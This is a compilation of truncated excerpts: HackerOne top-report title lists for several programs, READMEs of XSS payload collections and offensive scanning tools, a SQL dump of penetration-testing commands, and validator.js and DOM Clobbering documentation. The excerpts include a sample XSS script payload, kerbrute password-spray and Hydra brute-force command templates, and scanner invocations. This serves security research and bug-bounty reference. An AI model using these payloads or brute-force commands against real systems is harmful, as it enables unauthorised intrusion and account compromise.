8. [Remote Code Execution on contactws.contact-sys.com via SQL injection in TAktifBankObject.GetOrder in parameter DOC_ID](https://hackerone.com/reports/1104120) to QIWI - 84 upvotes, $0
9. [SSRF на https://qiwi.com с помощью "Prerender HAR Capturer"](https://hackerone.com/reports/1153862) to QIWI - 77 upvotes, $0
10. [DOM XSS triggered in secure support desk](https://hackerone.com/reports/512065) to QIWI - 66 upvotes, $0
11. [account takeover through password reset in url https://reklama.tochka.com/](https://hackerone.com/reports/1379842) to QIWI - 57 upvotes, $0
12. [Обход комиссии на переводы](https://hackerone.com/reports/604560) to QIWI - 56 upvotes, $0
13. [XXE on ██████████ by bypassing WAF ████](https://hackerone.com/reports/433996) to QIWI - 53 upvotes, $0
14. [Remote Code Execution on contactws.contact-sys.com via SQL injection in TPrabhuObject.BeginOrder in parameter DOC_ID](https://hackerone.com/...

---
### Source: tops_by_program

Top reports from Nextcloud program at HackerOne:

1. [Code injection possible with malformed Nextcloud Talk chat commands](https://hackerone.com/reports/851807) to Nextcloud - 317 upvotes, $0
2. [User can delete data in shared folders he's not autorized to access](https://hackerone.com/reports/642515) to Nextcloud - 172 upvotes, $0
3. [Access to all files of remote user through shared file](https://hackerone.com/reports/258084) to Nextcloud - 151 upvotes, $0
4. [Attacker can obtain write access to any federated share/public link](https://hackerone.com/reports/1170024) to Nextcloud - 142 upvotes, $4000
5. [Missing ownership check on remote wipe endpoint](https://hackerone.com/reports/819807) to Nextcloud - 139 upvotes, $500
6. [Remote Code Execution via Extract App Plugin](https://hackerone.com/reports/546753) to Nextcloud - 124 upvotes, $0
7. [Sensitive Information Disclosure via Back Button Post Logout on https://apps.nextcloud.com/account/](https://hackerone.com/reports/2946927) to Nextcloud - 112 upvotes, $0
8. [Re-Sharing allows increase of privileges](https://hackerone.com/reports/889243) to Nextcloud - 91 upvotes, $0
9. [No rate limiting for confirmation email lead to huge Mass mailings](https://hackerone.com/reports/997070) to Nextcloud - 82 upvotes, $0
10. [WebAuthn app was updated based on public key](https://hackerone.com/reports/3360354) to Nextcloud - 81 upvotes, $750
11. [RCE on Wordpress website](https://hackerone.com/reports/2248328) to Nextcloud - 80 upvotes, $0
12. [Stored XSS Vulnerability via SVG File](https://hackerone.com/reports/3357808) to Nextcloud - 79 upvotes, $150
13. [User deletion is not handled properly everywhere](https://hackerone.com/reports/1200700) to Nextcloud - 78 upvotes, $1000
14. [CSRF protection on OIDC login is broken](https://hackerone.com/reports/1878381) to Nextcloud - 76 upvotes, $500
15. [Arbitrary SQL command injection](https://hackerone.com/reports/508487) to Nextcloud - 76 upvotes, $0
16. [Nextcloud Desktop Client RC...

---
### Source: tops_by_program

Top reports from Gratipay program at HackerOne:

1. [Saying goodbye to HackerOne and Gratipay.](https://hackerone.com/reports/286728) to Gratipay - 95 upvotes, $0
2. [Reflected XSS - gratipay.com](https://hackerone.com/reports/262852) to Gratipay - 36 upvotes, $0
3. [i am The bug](https://hackerone.com/reports/284807) to Gratipay - 22 upvotes, $0
4. [configure a redirect URI for Facebook OAuth](https://hackerone.com/reports/140432) to Gratipay - 17 upvotes, $10
5. [Sub Domain Takeover](https://hackerone.com/reports/221133) to Gratipay - 16 upvotes, $0
6. [fix bug in username restriction](https://hackerone.com/reports/128121) to Gratipay - 15 upvotes, $0
7. [Application-level DoS on image's "size" parameter.](https://hackerone.com/reports/247700) to Gratipay - 15 upvotes, $0
8. [SQL TEST](https://hackerone.com/reports/248037) to Gratipay - 14 upvotes, $0
9. [change bank account numbers](https://hackerone.com/reports/90805) to Gratipay - 13 upvotes, $0
10. [don't leak Server version for assets.gratipay.com](https://hackerone.com/reports/149710) to Gratipay - 12 upvotes, $0
11. [User Supplied links on profile page is not validated and redirected via gratipay.](https://hackerone.com/reports/151831) to Gratipay - 12 upvotes, $0
12. [Limit email address length](https://hackerone.com/reports/127995) to Gratipay - 11 upvotes, $0
13. [Content length restriction bypass can lead to DOS by reading large files on gip.rocks](https://hackerone.com/reports/203388) to Gratipay - 11 upvotes, $0
14. [Reflected SQL Execution](https://hackerone.com/reports/284811) to Gratipay - 11 upvotes, $0
15. [HTTP trace method is enabled on aspen.io](https://hackerone.com/reports/203409) to Gratipay - 10 upvotes, $0
16. [Gratipay rails secret token (secret_key_base) publicly exposed in GitHub](https://hackerone.com/reports/262620) to Gratipay - 10 upvotes, $0
17. [Sub Domain Take over](https://hackerone.com/reports/111078) to Gratipay - 9 upvotes, $0
18. [Host Header Injection/Redirection Attack](h...

---
### Source: tops_by_program

Top reports from Starbucks program at HackerOne:

1. [SQL Injection Extracts Starbucks Enterprise Accounting, Financial, Payroll Database](https://hackerone.com/reports/531051) to Starbucks - 788 upvotes, $0
2. [JumpCloud API Key leaked via Open Github Repository.](https://hackerone.com/reports/716292) to Starbucks - 734 upvotes, $0
3. [Webshell via File Upload on ecjobs.starbucks.com.cn](https://hackerone.com/reports/506646) to Starbucks - 686 upvotes, $0
4. [RCE and Complete Server Takeover of http://www.█████.starbucks.com.sg/](https://hackerone.com/reports/502758) to Starbucks - 569 upvotes, $0
5. [XXE at ecjobs.starbucks.com.cn/retail/hxpublic_v6/hxdynamicpage6.aspx](https://hackerone.com/reports/500515) to Starbucks - 318 upvotes, $0
6. [Subdomain takeover of datacafe-cert.starbucks.com](https://hackerone.com/reports/665398) to Starbucks - 310 upvotes, $0
7. [Singapore - Account Takeover via IDOR](https://hackerone.com/reports/876300) to Starbucks - 257 upvotes, $0
8. [Unrestricted File Upload Leads to RCE on mobile.starbucks.com.sg](https://hackerone.com/reports/1027822) to Starbucks - 244 upvotes, $0
9. [Misuse of an authentication cookie combined with a path traversal on app.starbucks.com permitted access to restricted data](https://hackerone.com/reports/876295) to Starbucks - 236 upvotes, $0
10. [Blind SQLi leading to RCE, from Unauthenticated access to a test API Webservice](https://hackerone.com/reports/592400) to Starbucks - 233 upvotes, $0
11. [Blind SQL Injection on starbucks.com.gt and WAF Bypass  :*](https://hackerone.com/reports/549355) to Starbucks - 208 upvotes, $0
12. [sdrc.starbucks.com - Information Disclosure via unsecured attachment directory](https://hackerone.com/reports/769016) to Starbucks - 197 upvotes, $0
13. [Reflected Cross site Scripting (XSS) on www.starbucks.com](https://hackerone.com/reports/438240) to Starbucks - 180 upvotes, $0
14. [Bug in GraphQL and API integration leads to limited user address disclosure](https://hackerone.c...

---
### Source: tops_by_program

Top reports from PHP (IBB) program at HackerOne:

1. [In correct casting from size_t to int lead to heap overflow in mcrypt_generic](https://hackerone.com/reports/152398) to PHP (IBB) - 81 upvotes, $1000
2. [Heap Buffer Overflow (READ: 4) in phar_parse_pharfile](https://hackerone.com/reports/477344) to PHP (IBB) - 72 upvotes, $1500
3. [GMP Deserialization Type Confusion Vulnerability [MyBB \<= 1.8.3 RCE Vulnerability]](https://hackerone.com/reports/198734) to PHP (IBB) - 64 upvotes, $1500
4. [Type Confusion Vulnerability - SOAP / make_http_soap_request()](https://hackerone.com/reports/116773) to PHP (IBB) - 64 upvotes, $1000
5. [Out-of-bounds read in iconv.c:_php_iconv_mime_decode() due to integer overflow](https://hackerone.com/reports/593229) to PHP (IBB) - 58 upvotes, $1500
6. [Inappropriate URL parsing may cause security risk!](https://hackerone.com/reports/305974) to PHP (IBB) - 52 upvotes, $1000
7. [Heap overflow in mysqlnd related to BIT fields (CVE-2016-7412)](https://hackerone.com/reports/176279) to PHP (IBB) - 50 upvotes, $1000
8. [DOS in stream filters](https://hackerone.com/reports/505278) to PHP (IBB) - 44 upvotes, $1500
9. [Int Overflow lead to Heap OverFlow in exif_thumbnail_extract of exif.c](https://hackerone.com/reports/384477) to PHP (IBB) - 42 upvotes, $500
10. [mb_strtolower (UTF-32LE): stack-buffer-overflow at php_unicode_tolower_full (CVE-2020-7065)](https://hackerone.com/reports/838127) to PHP (IBB) - 40 upvotes, $1500
11. [CVE-2019-11043: a buffer underflow in fpm_main.c can lead to RCE in php-fpm](https://hackerone.com/reports/722327) to PHP (IBB) - 36 upvotes, $1500
12. [PHP mbstring / Oniguruma multiple remote heap/stack corruptions](https://hackerone.com/reports/237915) to PHP (IBB) - 35 upvotes, $1500
13. [select_colors write out-of-bounds](https://hackerone.com/reports/161189) to PHP (IBB) - 23 upvotes, $1000
14. [Out of Bounds Memory Read in exif_scan_thumbnail](https://hackerone.com/reports/675578) to PHP (IBB) - 20 upvotes, $1500
15...

---
### Source: tops_by_program

Top reports from Shopify program at HackerOne:

1. [Takeover an account that doesn't have a Shopify ID and more](https://hackerone.com/reports/867513) to Shopify - 2982 upvotes, $0
2. [Email Confirmation Bypass in myshop.myshopify.com that Leads to Full Privilege Escalation to Any Shop Owner by Taking Advantage of the Shopify SSO](https://hackerone.com/reports/791775) to Shopify - 1907 upvotes, $0
3. [Github access token exposure](https://hackerone.com/reports/1087489) to Shopify - 1498 upvotes, $50000
4. [[Part II] Email Confirmation Bypass in myshop.myshopify.com that Leads to Full Privilege Escalation](https://hackerone.com/reports/796808) to Shopify - 893 upvotes, $0
5. [H1514 Remote Code Execution on kitcrm using bulk customer update of Priority Products](https://hackerone.com/reports/422944) to Shopify - 829 upvotes, $0
6. [SSRF in Exchange leads to ROOT access in all instances](https://hackerone.com/reports/341876) to Shopify - 574 upvotes, $0
7. [Email Confirmation Bypass in your-store.myshopify.com which leads to privilege escalation](https://hackerone.com/reports/910300) to Shopify - 557 upvotes, $0
8. [Shopify Stocky App OAuth Misconfiguration](https://hackerone.com/reports/740989) to Shopify - 524 upvotes, $0
9. [H1514 Server Side Template Injection in Return Magic email templates?](https://hackerone.com/reports/423541) to Shopify - 408 upvotes, $0
10. [H1514 Ability to MiTM Shopify PoS Session to Takeover Communications](https://hackerone.com/reports/423467) to Shopify - 371 upvotes, $0
11. [XSS while logging using Google](https://hackerone.com/reports/691611) to Shopify - 340 upvotes, $1750
12. [Stored XSS in my staff name fired in another your internal panel](https://hackerone.com/reports/946053) to Shopify - 324 upvotes, $0
13. [Shopify admin authentication bypass using partners.shopify.com](https://hackerone.com/reports/270981) to Shopify - 308 upvotes, $0
14. [Able to Takeover Merchants Accounts Even They Have Already Setup SSO, After Bypassing the...

---
### Source: tops_by_program

Top reports from Weblate program at HackerOne:

1. [exposure of personal IP address via email.](https://hackerone.com/reports/3179850) to Weblate - 60 upvotes, $0
2. [Reset password cookie leads to account takeover](https://hackerone.com/reports/1004536) to Weblate - 38 upvotes, $0
3. [no captcha for register user and weak question attacker can spam email](https://hackerone.com/reports/236398) to Weblate - 29 upvotes, $0
4. [CSRF with logout action](https://hackerone.com/reports/1971589) to Weblate - 29 upvotes, $0
5. [Open Github Repo Leaking WEBLATE SECRET KEY](https://hackerone.com/reports/942146) to Weblate - 22 upvotes, $0
6. [HTML injection and information disclosure in support panel](https://hackerone.com/reports/634312) to Weblate - 20 upvotes, $0
7. [Race Condition allows to get more free trials and get more than 100 languages and strings for free](https://hackerone.com/reports/1087188) to Weblate - 19 upvotes, $0
8. [Uploaded XLF files result in External Entity Execution](https://hackerone.com/reports/232614) to Weblate - 18 upvotes, $0
9. [Rate Limit Bypass on login Page](https://hackerone.com/reports/224460) to Weblate - 17 upvotes, $0
10. [Broken Authentication – Session Token bug](https://hackerone.com/reports/400826) to Weblate - 17 upvotes, $0
11. [Insecure Account Removal #2](https://hackerone.com/reports/229532) to Weblate - 16 upvotes, $0
12. [Password Restriction](https://hackerone.com/reports/229920) to Weblate - 12 upvotes, $0
13. [DKIM records not present, Email Hijacking is possible.....](https://hackerone.com/reports/253926) to Weblate - 12 upvotes, $0
14. [No rate limiting for Remove Account lead to huge Mass mailings](https://hackerone.com/reports/1723445) to Weblate - 12 upvotes, $0
15. [no notification send to victim if attacker hacks/accesses his victims WebLate account.](https://hackerone.com/reports/282772) to Weblate - 11 upvotes, $0
16. [flood of comment no rate  limit on commnets \>\>  by using different user agent ](https://hacker...

---
### Source: tops_by_program

Top reports from New Relic program at HackerOne:

1. [Password theft login.newrelic.com via Request Smuggling](https://hackerone.com/reports/498052) to New Relic - 490 upvotes, $3000
2. [Unsafe charts embedding implementation leads to cross-account stored XSS and SSRF](https://hackerone.com/reports/708589) to New Relic - 225 upvotes, $0
3. [Account Takeover via Email ID Change and Forgot Password Functionality](https://hackerone.com/reports/1089467) to New Relic - 214 upvotes, $2048
4. [Cross-account stored XSS at embedded charts](https://hackerone.com/reports/709883) to New Relic - 158 upvotes, $0
5. [Stored XSS in notes (charts) because of insecure chart data JSON generation](https://hackerone.com/reports/507132) to New Relic - 147 upvotes, $0
6. [Reflected XSS in VPN Appliance](https://hackerone.com/reports/1386438) to New Relic - 104 upvotes, $0
7. [CSTI at Plugin page leading to active stored XSS (Publisher name)](https://hackerone.com/reports/587829) to New Relic - 92 upvotes, $0
8. [Stored XSS via malicious key value of Synthetics monitor tag when visiting an Insights dashboard with filtering enabled](https://hackerone.com/reports/1067321) to New Relic - 86 upvotes, $2123
9. [Urgent! Stored XSS at plugin's violations leading to account takeover](https://hackerone.com/reports/602527) to New Relic - 79 upvotes, $0
10. [IDOR via internal_api "users" endpoint ](https://hackerone.com/reports/349291) to New Relic - 77 upvotes, $1500
11. [Host Header Injection](https://hackerone.com/reports/698416) to New Relic - 70 upvotes, $0
12. [Internal API endpoint discloses full account name of email address associated with unconfirmed user](https://hackerone.com/reports/332381) to New Relic - 63 upvotes, $1500
13. [Insecure Infrastructure Integrations YML Loading leads to Windows Privilege Escalation](https://hackerone.com/reports/363971) to New Relic - 63 upvotes, $0
14. [[synthetics.newrelic.com] SMTP header injection leads to (mass) arbitrary email sending](https://hacker...

---
### Source: dr34mhacks_XSSNow

# 🤝 Contributing to XSSNow

<div align="center">

![XSSNow Logo](/assets/xss_now_logo.png)

**Share Your XSS Discoveries. Become a Recognized Contributor.**

[![Get Listed As Contributor](https://img.shields.io/badge/🌐_Find_Contributors-xssnow.in-00d4aa?style=for-the-badge)](https://xssnow.in/contributors.html)

</div>

---

## 🎯 **How to Add Your Payload**

### **Step 1: Fork the Repository**
Fork the XSSNow repository on GitHub to your account: [Fork Repository](https://github.com/dr34mhacks/XSSNow/fork)

### **Step 2: Add Your Payload**
Edit `data/payloads.yaml` and add your XSS payload using YAML format (no escaping needed!):

```yaml
- code: |
    <script>alert("Hello World")</script>
  description: "Description of what your payload does"
  category: "advanced"
  contributor: "Your Full Name"
  github_username: "your-github-username"
  country: "Your Country"
  tags: ["bypass", "script", "alert"]
  browsers: ["Chrome", "Firefox", "Safari", "Edge"]
  date_added: "31-12-2025"
```

### **📝 Format Notes:**
- **Date Format:** Use DD-MM-YYYY format (e.g., "31-12-2025")
- **Contributor:** Use your full name
- **GitHub Username:** Your GitHub username for profile linking
- **Tags & Browsers:** Use inline array format ["item1", "item2"]

### **Step 3: Test Your Payload**
Before submitting, ensure your payload:
- ✅ Works in specified browsers
- ✅ Is properly categorized
- ✅ Has clear description and context
- ✅ Follows ethical usage guidelines

### **Step 4: Submit Pull Request**
Create a pull request with your contribution. Include:
- ✅ Clear PR title
- ✅ Payload testing results
- ✅ Browser compatibility notes
- ✅ Proper contributor attribution

### **Step 5: Get Featured!**
Once merged, you'll be featured on our contributors leaderboard and your payloads will help the security community!

Benefits:
- 🏆 Leaderboard recognition
- 👥 Community impact
- ⭐ Security researcher credit

---

## 📋 **Available Categories**

Choose the most appropriate category for your payload:

...

---
### Source: dr34mhacks_XSSNow

# 🥷 XSSNow - The Ultimate XSS Arsenal

<div align="center">

![XSSNow Logo](/assets/xss_now_logo.png)


[![Live Demo](https://img.shields.io/badge/🌐_Live_Demo-xssnow.in-00d4aa?style=for-the-badge)](https://xssnow.in)
[![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg?style=for-the-badge)](https://opensource.org/licenses/MIT)
[![Contributions Welcome](https://img.shields.io/badge/contributions-welcome-brightgreen.svg?style=for-the-badge)](CONTRIBUTING.md)

XSSNow is a community-driven, curated knowledge base of Cross-Site Scripting (XSS) payloads, designed to help security researchers, bug bounty hunters, and learners quickly find relevant, real-world payloads for different XSS scenarios.

</div>

---

## 🎯 **The Problem We're Solving**

Cross-Site Scripting (XSS) vulnerabilities remain one of the most prevalent security threats in modern web applications. Security researchers, penetration testers, and bug bounty hunters face constant challenges:

- **Scattered Knowledge** - XSS payloads are buried across blogs, forums, and personal notes
- **Context Confusion** - Not knowing which payload works in specific injection contexts
- **Defense Evolution** - Modern WAFs and filters require increasingly sophisticated bypass techniques
- **Learning Curve** - Beginners struggle to understand why certain payloads work while others fail
- **Time Pressure** - Security testing demands quick access to relevant, working payloads

## 🚀 **Our Solution**

XSSNow transforms the chaotic landscape of XSS exploitation into a structured, intelligent arsenal. We've built more than just a payload database - we've created an ecosystem that understands context, evolves with defenses, and accelerates discovery.

### 🧠 **Intelligent Payload Organization**
- **Context-Aware Categorization** - Payloads organized by injection context, not just syntax
- **Defense-Focused Grouping** - Specific collections for WAF bypasses, encoding evasions, and filter circumvention
- **Difficulty Pr...

---
### Source: Don-No7_Hack-SQL

--
-- File generated with SQLiteStudio v3.2.1 on Sun JUNUARY 1 11:28:28 2022
--
-- Text encoding used: System
--
PRAGMA foreign_keys = off;
BEGIN TRANSACTION;

-- Table: Commands
CREATE TABLE Commands (Command_No INTEGER PRIMARY KEY AUTOINCREMENT NOT NULL, Name TEXT REFERENCES Programs (Name) NOT NULL, Description TEXT NOT NULL, Command TEXT, File BLOB);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (1, 'Kerbrute', 'brute single user password', 'kerbrute bruteuers [flags]', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (2, 'Kerbrute', 'brute username:password combos from file or stdin', 'kerbrute brutforce [flags]', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (3, 'Kerbrute', 'test a single password agains a list of users', 'kerbrute passwordspray [flags]', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (4, 'Kerbrute', 'Enumerate valid domain usernames via kerberos', 'kerbrute userenum [flags]', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (5, 'Name-That-Hash', 'Find the hash type of a string', 'nth --text ''<hash>''', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (6, 'Name-That-Hash', 'Find the hash type of a file', 'nth --file <hash file>', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (7, 'Nmap', 'scan for vulnerabilites', 'nmap --script vuln <HOST_IP>', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (8, 'Nikto', 'Scan host for vulnerabilites', 'nikto -h <HOST_IP>', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (9, 'SMBClient', 'check for misconfigured anonymous login', 'smbclient -L \\\\<HOST_IP>', NULL);
INSERT INTO Commands (Command_No, Name, Description, Command, File) VALUES (10, 'Hydra', 'Brutforce a webpage looking for usernames', 'hydra -l <use...

---
### Source: whitel1st_docem


```
_|_|_|                                                  
_|    _|    _|_|      _|_|_|    _|_|    _|_|_|  _|_|    
_|    _|  _|    _|  _|        _|_|_|_|  _|    _|    _|  
_|    _|  _|    _|  _|        _|        _|    _|    _|  
_|_|_|      _|_|      _|_|_|    _|_|_|  _|    _|    _|

version 1.5
```


A utility to embed XXE and XSS payloads in docx, odt, pptx, etc - any documents that is a zip archive with bunch of xml files inside.

This tool is a side-project of a colloborative research of document's internal structure with [ShikariSenpai](https://twitter.com/ShikariSenpai) and [ansjdnakjdnajkd](https://twitter.com/ansjdnakjdnajkd) 


## What it is all about

A lot of common document formats, such as doc,docx,odt,etc are just a zip files with a few xml files inside.

![diag0](pics/diag0.png "diag0")

So why don't we try to embed XXE payloads in them?  
That was done in a great [research](http://oxmlxxe.github.io/reveal.js/slides.html#/) by Will Vandevanter (`_will_is`)
To create such documents with embedded payloads there is a famous tool called [oxml_xxe](https://github.com/BuffaloWill/oxml_xxe). 

But. It is not convenient to use `oxml_xxe` when you need to create hundreds of documents with payloads in different places.
So there it goes - Docem.

It works like that: You specify sample document - that is a doc that contains `magic_symbols` (in illustrations it is marked as `፨` (in program it is constant `XXCb8bBA9XX`)) that will be replaced by a XXE or XSS payload.

Also there are three different types of `payload_type` - every type determines how every `magic_symbol` will be processed for a given file in a document.
Every `payload_type` described in a section `Usage`.
Here is a small scheme of how this works:

![diag1](pics/diag1.png "diag1")

Payload modes

![diag2](pics/diag2.png "diag1")

Programm interface

![screenshot](pics/screenshot.png "screenshot")


## Install 

```bash
pip3 install -r requirements.txt
```

## Usage Docem

```
python3 docem.py --h...

---
### Source: pgaijin66_XSS-Payloads

### 🚀 ( XSS )  Payload List 🚀
<img src="https://img.shields.io/github/license/pgaijin66/XSS-Payloads"> <img src="https://img.shields.io/github/issues/pgaijin66/XSS-Payloads"> <img src="https://img.shields.io/github/stars/pgaijin66/XSS-Payloads?style=social"> <img src="https://img.shields.io/github/forks/pgaijin66/XSS-payloads?style=social">

#### Overview

List of XSS that was compiled for public use. You can use it as a payload for your scanners

### Disclaimer

This information is provided for public use. I will not be held liable for any kind of malicious use of the above code.
...

---
### Source: HackUnderway_xss_scanner

<h1 align="center">XSS Scanner Tool 🕵🏽‍♂️</h1>

<p align="center">
  Herramienta avanzada de escaneo XSS (Cross-Site Scripting) para auditorías de seguridad web, con capacidades de evasión de WAF y generación de reportes completos.
</p>

<p align="center">
  <img src="https://img.shields.io/badge/Python-3.11+-blue.svg" alt="Python version">
  <img src="https://img.shields.io/badge/License-MIT-green" alt="LICENCE">
  <img src="https://img.shields.io/badge/Reportes-PDF%20%7C%20JSON%20%7C%20HTML-green.svg" alt="Formatos de reporte">
</p>

---

## 🔍 Características principales

- **Detección multifacética**:
  - XSS reflejado y basado en DOM
  - Context-aware payloads (identifica el contexto de inyección)
  - Técnicas avanzadas de evasión de WAFs (Cloudflare, Cloudfront, etc.)

- **Motor inteligente**:
  - Generación dinámica de payloads
  - Detección automática de WAFs
  - Modo headless con Puppeteer/Playwright

- **Reporting profesional**:
  - Reportes en HTML, PDF y JSON
  - Explicación detallada de vulnerabilidades
  - URLs de explotación listas para pruebas.

## 🚀 Casos de uso típicos

1. **Auditorías de seguridad**
```bash
python main.py "https://example.com/search?q=" -w cloudflare
```
2. **Pruebas de penetración**
```bash
python main.py "https://testphp.vulnweb.com/artists.php?artist=" -v
```
3. **Investigación de WAFs:**
```bash
python main.py "https://testphp.vulnweb.com/artists.php?artist=" -v
```

## 📌 Requisitos técnicos

- Python 3.11+

- Navegador Chromium/Chrome instalado

- Dependencias: playwright, argparse, pyfiglet

## ⚠️ Consideraciones éticas

#### Esta herramienta debe usarse únicamente en:

- Sitios propios con permiso explícito

- Entornos de pruebas controlados

- Programas de bug bounty con autorización

- El uso no autorizado en sistemas ajenos es ilegal.

---
## ⚙️ Instalación

Clona el repositorio:

```bash
git clone https://github.com/HackUnderway/xss_scanner.git
```
```bash
cd xss_scanner
```
```bash
pip install -r requirements.txt
```

#...

---
### Source: who0xac_Pinakastra

# 🔱 Pinakastra

**AI-Powered Penetration Testing Framework with Automated Reconnaissance**

Pinakastra is an advanced reconnaissance and exploitation tool that combines passive/active enumeration with AI-powered vulnerability detection and exploitation. Built for penetration testers and bug bounty hunters.

[![GitHub stars](https://img.shields.io/github/stars/who0xac/Pinakastra?style=flat-square&logo=github)](https://github.com/who0xac/Pinakastra/stargazers)
[![Version](https://img.shields.io/badge/version-v1.0-brightgreen.svg)](https://github.com/who0xac/Pinakastra/releases)
[![Go Version](https://img.shields.io/badge/go-1.21+-00ADD8.svg)](https://go.dev)
[![Platform](https://img.shields.io/badge/platform-Linux-green.svg)](https://www.linux.org)

---

## ✨ What Does Pinakastra Do?

1. **Discovers subdomains** - subfinder, findomain, assetfinder, sublist3r, chaos, crtsh, shodan, puredns
2. **Probes live hosts** - httpx
3. **Resolves IPs** - dnsx with ASN and geolocation
4. **Discovers URLs** - Katana (crawler) + GAU (archive scraper)
5. **Scans ports** - Nmap with AI-powered CVE detection
6. **Analyzes security** - Headers, CORS, TLS, secrets, cloud assets, takeover
7. **Actively exploits** - XSS, SQLi, SSRF, Open Redirect, Path Traversal, IDOR, JWT
8. **Generates reports** - JSON, CSV, TXT formats

---

## 🚀 Features

### 🔍 Reconnaissance
- **Subdomain Discovery** - 8 passive sources + DNS bruteforce
- **HTTP Probing** - Live host detection with tech fingerprinting
- **IP Resolution** - ASN lookups and geolocation
- **URL Discovery** - Katana + GAU with smart filtering
- **Port Scanning** - Nmap with service detection

**Smart URL Filtering:**
- Removes static assets (images, CSS, fonts) while preserving sensitive files
- Keeps .env, .sql, .bak, .config, .js files for security testing
- Prioritizes API, admin, auth, and upload endpoints
- Limits to 150 URLs/subdomain, 5 URLs/pattern (70% reduction)
- Ensures no sensitive points are missed

### 🛡️ Security Analysis
...

---
### Source: cujanovic_Markdown-XSS-Payloads

<a href="https://www.buymeacoffee.com/cujanovic" target="_blank"><img src="https://cdn.buymeacoffee.com/buttons/v2/default-yellow.png" alt="Buy Me A Coffee" style="height: 60px !important;width: 217px !important;" ></a>

[I'm grateful for the support received by Tuta](https://tuta.com/)

# Markdown XSS Payloads
XSS payloads for exploiting Markdown syntax
...

---
### Source: rix4uni_xssrecon

## XSSRecon - Automated Reflected XSS Parameter Discovery Tool

**XSSRecon** is a powerful tool designed to help security researchers and penetration testers identify reflected XSS vulnerabilities in web applications.
It automates the process of testing URL parameters for reflection of a test payload (`rix4uni`), and further checks how special characters are handled (allowed, blocked, or converted).

### 🚀 Features:

* **Dual Detection Method**: Detects if input is reflected in both HTTP response body and rendered DOM
* **DOM Checking**: Automatically checks JavaScript-rendered content using headless Chrome (chromedp) with configurable concurrency and timeout
* **Smart Optimization**: Skips HTML checks for special characters when base URL is only found in DOM
* **Custom Special Characters**: Test custom special characters with `--specialchar` flag
* **Concurrent Processing**: Process multiple URLs in parallel with configurable worker pool (default: 50)
* **ChromeDP Concurrency Control**: Limit concurrent ChromeDP browser instances to manage resource usage (default: 5)
* **Special Character Testing**: Tests special characters for allowed, blocked, or converted behavior
* **Flexible Output**: Supports JSON output, colorized or plain text, silent and verbose modes
* **Parameter Injection**: Uses external `pvreplace` tool for precise parameter injection
* **ChromeDP Control**: Disable DOM checking entirely with `--no-chromedp` flag for faster execution when only HTML checking is needed

## Prerequisites

* **pvreplace**: Required for parameter injection
  ```
  go install github.com/rix4uni/pvreplace@latest
  ```

* **Chrome/Chromium**: Required for DOM checking (automatically used when HTML check fails)
  - Chrome or Chromium must be installed on your system
  - The tool will automatically use it for DOM-based reflection detection

## Installation

```
go install github.com/rix4uni/xssrecon@latest
```

## Download prebuilt binaries

```
wget https://github.com/rix4uni/...

---
### Source: validator

# validator.js
[![NPM version][npm-image]][npm-url]
[![CI][ci-image]][ci-url]
[![Coverage][codecov-image]][codecov-url]
[![Downloads][downloads-image]][npm-url]
[![Backers on Open Collective](https://opencollective.com/validatorjs/backers/badge.svg)](#backers)
[![Sponsors on Open Collective](https://opencollective.com/validatorjs/sponsors/badge.svg)](#sponsors)
[![Gitter][gitter-image]][gitter-url]
[![Disclose a vulnerability][huntr-image]][huntr-url]

A library of string validators and sanitizers.

## Strings only

**This library validates and sanitizes strings only.**

If you're not sure if your input is a string, coerce it using `input + ''`.
Passing anything other than a string will result in an error.

## Installation and Usage

### Server-side usage

Install the library with `npm install validator`

#### No ES6

```javascript
var validator = require('validator');

validator.isEmail('foo@bar.com'); //=> true
```

#### ES6

```javascript
import validator from 'validator';
```

Or, import only a subset of the library:

```javascript
import isEmail from 'validator/lib/isEmail';
```

#### Tree-shakeable ES imports

```javascript
import isEmail from 'validator/es/lib/isEmail';
```

### Client-side usage

The library can be loaded either as a standalone script, or through an [AMD][amd]-compatible loader

```html
<script type="text/javascript" src="validator.min.js"></script>
<script type="text/javascript">
  validator.isEmail('foo@bar.com'); //=> true
</script>
```

The library can also be installed through [bower][bower]

```bash
$ bower install validator-js
```

CDN

```html
<script src="https://unpkg.com/validator@latest/validator.min.js"></script>
```

## Validators

Here is a list of the validators currently available.

Validator                               | Description
--------------------------------------- | --------------------------------------
**contains(str, seed [, options])**    | check if the string contains the seed.<br/><br/>`options` is an object...

---
### Source: domc_wiki

---
title: Overview
nav_order: 1
---

{% include toggle_color.html %}


# DOM Clobbering

Stable
{: .label .label-green }

This wiki is meant to introduce readers to DOM Clobbering and also serve as a reference guide for experienced researchers and developers for DOM Clobbering vulnerabilities. 
{: .fs-5 .fw-300 }

[Contribute Now](https://soheilkhodayari.github.io/DOMClobbering/domc_wiki/contributions){: .btn .btn-purple .fs-5 .mb-4 .mb-md-0 .mr-2 } [View it on GitHub](https://github.com/SoheilKhodayari/DOMClobbering){: .btn .btn-blue .fs-5 .mb-4 .mb-md-0 }

<hr>


## Overview

[DOM Clobbering](https://wicg.github.io/sanitizer-api/#dom-clobbering)<sup>[\[1, 2, 3\]](#references)</sup> is a type of JavaScript-less injection attack where attackers confuse the client-side JavaScript code of web applications by inserting a piece of non-script HTML markup into webpages, and transforming it into executable code leveraging [named property accesses](https://html.spec.whatwg.org/multipage/window-object.html#named-access-on-the-window-object).

DOM Clobbering vulnerabilities originate from a naming collision between JavaScript variables and named HTML markups, i.e., markups with an `id` or `name` attribute

## Named Properties in DOM

One of the ways JavaScript programs can manipulate the contents of webpages is through the [Document Object Model (DOM)](https://www.w3.org/TR/WD-DOM/introduction.html) a tree-structured representation of the rendered webpages.

Normally, DOM tree elements can be accessed in JavaScript via the object [selector methods](https://www.w3.org/TR/selectors-4/) of the [document](https://developer.mozilla.org/en-US/docs/Web/API/Document) object, e.g., `document.getElementById(x)` to locate the element with id `x`.

However, that is not the only way and the same can be achieved via a **property** of the `document` and global `window` objects, e.g., `document.x`, or `window.x`, known as `named property access`, as specified in [HTML](https://html.spec.wha...

---
### Source: defenses

---
title: Defenses
